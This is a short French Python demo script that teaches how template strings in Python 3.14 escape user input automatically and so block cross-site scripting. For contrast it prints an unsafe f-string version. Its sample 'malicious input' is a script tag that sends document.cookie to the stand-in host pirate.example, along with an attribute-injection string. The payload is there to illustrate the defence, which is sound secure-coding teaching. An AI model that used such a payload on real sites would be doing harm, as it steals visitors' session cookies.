"""Démo 2 — HTML sans XSS : l'échappement est fait par la fonction, pas par vous.

Lancer :  python3.14 02_html_sans_xss.py
"""
from html import escape
from string.templatelib import Template, Interpolation


class HTMLSur(str):
    """Marque une chaîne déjà échappée (à ne pas ré-échapper)."""


def html(template: Template) -> HTMLSur:
    morceaux = []
    for partie in template:
        match partie:
            case str() as texte:                 # écrit par le développeur : fiable
                morceaux.append(texte)
            case Interpolation(HTMLSur() as fragment):   # fragment déjà sûr
                morceaux.append(fragment)
            case Interpolation(list() as elements):      # liste de fragments
                morceaux.append("".join(html(t"{e}") for e in elements))
            case Interpolation(value):           # tout le reste : on échappe
                morceaux.append(escape(str(value), quote=True))
    return HTMLSur("".join(morceaux))


# Une saisie utilisateur malveillante
commentaire = "<script>fetch('https://pirate.example/?c=' + document.cookie)</script>"
auteur = 'Moussa" onmouseover="alert(1)'

print("=== f-string : la faille XSS ===")
print(f'<p title="{auteur}">{commentaire}</p>')

print("\n=== t-string : échappé automatiquement ===")
print(html(t'<p title="{auteur}">{commentaire}</p>'))

print("\n=== Composition : les fragments imbriqués restent sûrs ===")
produits = ["Thiéboudienne", "Yassa <poulet>", "Mafé & riz"]
lignes = [html(t"<li>{p}</li>") for p in produits]
print(html(t"<ul>{lignes}</ul>"))
